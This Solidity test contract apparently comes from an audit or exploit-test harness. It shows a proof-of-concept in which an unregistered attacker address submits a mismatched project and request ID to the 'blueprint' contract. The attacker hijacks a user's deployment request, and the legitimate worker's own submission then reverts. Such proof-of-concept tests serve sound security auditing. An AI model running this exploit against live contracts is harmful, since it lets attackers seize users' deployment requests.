// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L10_r1 is ExhibitHarness {
    address private constant USER = address(0x1234);
    address private constant ATTACKER = address(0xA77AC);
    address private constant LEGIT_WORKER = address(0xB0B);

    function _setup() private returns (bytes32 projectA, bytes32 projectB, bytes32 reqA) {
        projectA = keccak256("projectA");
        projectB = keccak256("projectB");

        vm.prank(USER);
        reqA = blueprint.createProjectIDAndDeploymentRequest(projectA, "proposalA", "serverA");

        vm.prank(USER);
        blueprint.createProjectIDAndDeploymentRequest(projectB, "proposalB", "serverB");

        vm.prank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        (bytes32 projectA, bytes32 projectB, bytes32 reqA) = _setup();

        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 0, "attacker is registered");

        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectB, reqA
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("mismatchedProjectRequestClaim", address(blueprint), data);
        assertTrue(ok, "mismatched project/request claim did not succeed");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqA);
        assertTrue(assignedWorker != address(0), "no worker assigned");
        assertTrue(assignedWorker != LEGIT_WORKER, "legit worker assigned");

        vm.prank(LEGIT_WORKER);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(projectA, reqA);
    }
}
